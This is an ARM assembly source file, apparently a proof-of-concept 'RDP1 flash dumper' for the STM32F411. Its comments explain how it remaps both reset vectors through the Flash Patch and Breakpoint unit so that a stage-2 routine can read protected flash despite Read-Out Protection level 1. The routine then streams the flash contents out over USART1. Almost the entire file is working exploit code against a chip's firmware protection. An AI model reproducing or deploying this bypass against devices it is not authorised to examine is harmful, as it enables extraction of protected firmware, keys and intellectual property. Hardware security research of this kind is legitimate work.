/*
 * STM32F4 (F411) — RDP1 FLASH DUMPER (COMP0+COMP1 reset-vector remap)
 *
 * The working RDP1 recipe (see RDP1_FPB_INVESTIGATION.md):
 *   FPB remaps BOTH reset vectors into SRAM so the vector fetch touches ZERO flash:
 *     FP_COMP0=0x05 (addr 0x04 -> PC = stage2)   slot 0x20000020
 *     FP_COMP1=0x01 (addr 0x00 -> SP = 0x20005000) slot 0x20000024
 *   Remapping only PC (COMP0) faults the SP flash-read at RDP1 and stage2 never runs.
 * Stage 2 is entered as a FLASH-origin boot, so a DIRECT ldr from 0x08000000 is
 * permitted under RDP1 -> stream it over USART1.
 *
 * Protocol: "RDP1" + CPUID(4 LE) + flash bytes (LE words) from 0x08000000.
 * USART1 PA9 TX, 115200 8N1 @16MHz HSI. Load base 0x20000000, SP 0x20005000.
 */
.syntax unified
.thumb
.cpu cortex-m4

.section .text

.word 0x20005000
.word nop_sled + 1

nop_sled:
.rept 252
    nop
.endr

/* ===== STAGE 1: FPB COMP0(PC)+COMP1(SP) remap + LED solid ===== */
stage1_start:
    ldr r0, =0xB1B1B1B1
    ldr r1, =0x2000FF00
    str r0, [r1]
    ldr r0, =stage2_start + 1     /* PC(0x04) -> slot 0x20000020 */
    ldr r1, =0x20000020
    str r0, [r1]
    ldr r0, =0x20005000           /* SP(0x00) -> slot 0x20000024 */
    ldr r1, =0x20000024
    str r0, [r1]
    ldr r0, =0xE0002000
    movs r1, #3                   /* FP_CTRL EN+KEY */
    str r1, [r0, #0]
    movs r1, #0x20                /* FP_REMAP base 0x20000020 */
    str r1, [r0, #4]
    movs r1, #0x05                /* FP_COMP0 EN + addr 0x04 (PC) */
    str r1, [r0, #8]
    movs r1, #0x01                /* FP_COMP1 EN + addr 0x00 (SP) */
    str r1, [r0, #0x0C]
    bl usart_init
    ldr r5, =0x40020818
    ldr r1, =(1 << 29)           /* LED solid */
    str r1, [r5]
s1_loop:
    movs r0, #0x53               /* 'S' */
    bl uart_send_byte
    movs r0, #0x31               /* '1' */
    bl uart_send_byte
    ldr r2, =120000
1:  subs r2, #1
    bne 1b
    b s1_loop

/* ===== STAGE 2: header + direct flash dump ===== */
.align 2
stage2_start:
    ldr sp, =0x20005000
    cpsid i
    ldr r0, =0xE000ED08
    ldr r1, =0x20000000
    str r1, [r0]                 /* VTOR -> SRAM */
    ldr r0, =0xB2B2B2B2
    ldr r1, =0x2000FF04
    str r0, [r1]
    bl usart_init                /* r4 = USART1 base */
send_all:
    /* header "RDP1" (re-sent each pass so the host's scan can't miss a one-shot) */
    movs r0, #0x52
    bl uart_send_byte
    movs r0, #0x44
    bl uart_send_byte
    movs r0, #0x50
    bl uart_send_byte
    movs r0, #0x31
    bl uart_send_byte
    /* CPUID @ 0xE000ED00 */
    ldr r6, =0xE000ED00
    ldr r3, [r6]
    bl send_word
    /* dump flash 0x08000000 .. +0x200 (512 bytes), direct ldr (flash-origin) */
    ldr r5, =0x08000000
    ldr r7, =0x08000200
dump_loop:
    ldr r3, [r5]
    bl send_word
    adds r5, r5, #4
    cmp r5, r7
    blo dump_loop
    /* ~100ms gap, then resend the whole frame forever */
    ldr r2, =1600000
7:  subs r2, #1
    bne 7b
    b send_all

/* send r3 as 4 bytes LE; clobbers r0-r1 (r3 preserved by caller need not) */
send_word:
    push {r3, lr}
    mov r0, r3
    bl uart_send_byte
    ldr r3, [sp]
    lsrs r0, r3, #8
    bl uart_send_byte
    ldr r3, [sp]
    lsrs r0, r3, #16
    bl uart_send_byte
    ldr r3, [sp]
    lsrs r0, r3, #24
    bl uart_send_byte
    pop {r3, pc}

/* ===== USART1 init: PA9 AF7 TX + PC13 out; r4 = USART1 base ===== */
usart_init:
    ldr r0, =0x40023830
    ldr r1, [r0]
    orr r1, r1, #0x1
    orr r1, r1, #0x4
    str r1, [r0]
    ldr r0, =0x40023844
    ldr r1, [r0]
    orr r1, r1, #0x10
    str r1, [r0]
    movs r3, #2000
4:  subs r3, #1
    bne 4b
    ldr r0, =0x40020000
    ldr r1, [r0]
    bic r1, r1, #(0x3 << 18)
    orr r1, r1, #(0x2 << 18)
    str r1, [r0]
    ldr r0, =0x40020024
    ldr r1, [r0]
    bic r1, r1, #(0xF << 4)
    orr r1, r1, #(0x7 << 4)
    str r1, [r0]
    ldr r0, =0x40020800
    ldr r1, [r0]
    bic r1, r1, #(0x3 << 26)
    orr r1, r1, #(0x1 << 26)
    str r1, [r0]
    ldr r0, =0x40011008
    movs r1, #0x8B
    str r1, [r0]
    ldr r0, =0x4001100C
    movw r1, #0x2008
    str r1, [r0]
    ldr r4, =0x40011000
    bx lr

/* r4 = USART1 base; clobbers r0-r2 */
uart_send_byte:
    and r0, r0, #0xFF
    ldr r2, =200000
5:  ldr r1, [r4]
    tst r1, #0x80
    bne 6f
    subs r2, #1
    bne 5b
6:  str r0, [r4, #4]
    bx lr

.pool
